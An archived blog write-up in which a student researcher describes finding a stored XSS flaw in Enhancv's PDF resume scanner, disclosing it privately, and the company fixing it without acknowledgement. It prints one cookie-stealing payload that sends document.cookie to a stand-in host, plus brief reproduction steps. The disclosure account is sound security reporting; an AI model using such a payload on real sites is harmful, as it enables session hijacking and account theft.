# They Ignored My Bug Report but Fixed It Silently

- **Source URL:** https://medium.com/@0xw01f/they-ignored-my-bug-report-but-fixed-it-silently-my-experience-with-enhancv-a8ffe5e3e790?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20241123013535/https://medium.com/@0xw01f/they-ignored-my-bug-report-but-fixed-it-silently-my-experience-with-enhancv-a8ffe5e3e790
- **Fetched:** 2026-12-24
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7941 (id 7941)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Introduction

As a student passionate about cybersecurity, I love exploring web applications to learn more about real-world security practices. Recently, I discovered a **critical vulnerability** in Enhancv’s resume scanning feature. This bug had the potential to expose users’ session cookies, enabling attackers to hijack accounts or steal sensitive information.

I followed [responsible disclosure principles](https://cheatsheetseries.owasp.org/cheatsheets/Vulnerability_Disclosure_Cheat_Sheet.html), reporting the issue privately to Enhancv in good faith. However, despite my efforts, the company chose to remain silent. They eventually fixed the vulnerability — but without acknowledging my report. This experience taught me a lot about the challenges of ethical hacking, responsible disclosure, and the way companies handle (or fail to handle) vulnerability reports.

Here’s the story of how I found and reported the vulnerability, what went wrong, and what companies can learn from this experience.

# The Vulnerability

Enhancv is a platform designed to help users build professional resumes, offering features like resume templates and a **resume scanner**. This scanner allows users to upload their resumes in PDF format and analyses them for suggestions. While testing this feature, I uncovered a **Stored Cross-Site Scripting (XSS)** vulnerability that could be weaponized to:

1. Steal session cookies and hijack user accounts.
2. Perform unauthorized actions on behalf of victims.
3. Launch phishing campaigns by sharing malicious resume scan links.

## How It Worked

The vulnerability was caused by how Enhancv processed PDF metadata fields like “name” or “description.” By injecting malicious JavaScript into these fields, an attacker could execute scripts in the browser of anyone viewing the scan link.

For example, modifying a PDF’s metadata to include the following payload would trigger the attack:

`<img src="x" onerror="document.location='https://malicious.site?cookie='+btoa(document.cookie)">`
When a user uploaded the modified PDF to the resume scanner, the metadata was rendered as HTML without sanitization, allowing the JavaScript to execute.

# How I Discovered the Issue

I stumbled upon this vulnerability while experimenting with Enhancv’s resume scanner as part of my self-guided learning in cybersecurity. Here’s how I reproduced the issue (safely, using test accounts):

1. **Edit PDF Metadata:** I modified the “name” field in a sample PDF’s metadata using a tool like [Sejda](https://www.sejda.com/edit-pdf-metadata) and inserted an XSS payload.
2. **Upload the PDF**: I uploaded the modified PDF to Enhancv’s scanner.
3. **Trigger the XSS**: The payload executed immediately when I opened the scan link, redirecting the browser to a test URL while sending session cookies.
4. **Share the Link**: I verified that sharing the scan link triggered the same payload for others who opened it, confirming the potential for large-scale exploitation.

# Lessons Learned

## For Security Enthusiasts and Students Like Me:

1. **Always Follow Responsible Disclosure**:
Even when companies don’t respond, responsible disclosure protects users and demonstrates your ethical intentions.
2. **Be Ready for Silence**:
Unfortunately, not all companies value vulnerability reports or respond to researchers, even when the report is critical.
3. **Celebrate the Impact**:
Even if you don’t get acknowledgment, your work still matters. By reporting the vulnerability, you helped protect users and improve security.

# For Companies Like Enhancv

1. **Respect Researchers**:
Ignoring vulnerability reports is unprofessional and discourages ethical hackers from helping you in the future. A simple “thank you” goes a long way.
2. **Get Your Act Together**:
Make it easy for researchers to report vulnerabilities with a Vulnerability Disclosure Policy (VDP) and respond in a timely manner.
3. **Be Honest with Your Users**:
Silent fixes may patch vulnerabilities, but they erode trust. Acknowledge issues, thank those who report them, and show your users you take security seriously.
4. **Understand the Risk**:
You got lucky this was reported ethically. Next time, it could be someone who exploits the flaw instead. Take security seriously before it’s too late.

**More about this :** [https://cheatsheetseries.owasp.org/cheatsheets/Vulnerability\_Disclosure\_Cheat\_Sheet.html](https://cheatsheetseries.owasp.org/cheatsheets/Vulnerability_Disclosure_Cheat_Sheet.html)

# Takeaways

This experience has been an invaluable part of my learning journey as a student interested in cybersecurity. While it was frustrating to be ignored, I’m proud that my discovery led to a fix that protected Enhancv’s users.

To companies reading this: collaboration with ethical hackers benefits everyone. It strengthens your platform, protects your users, and shows that you take security seriously. To fellow students and aspiring researchers: don’t let silence discourage you. Your work matters, and it makes a difference.

# Disclaimer

*This article reflects my personal experience and is intended for educational purposes. All tests were conducted in a controlled environment using test accounts. No sensitive user data was accessed or exploited during this research.*
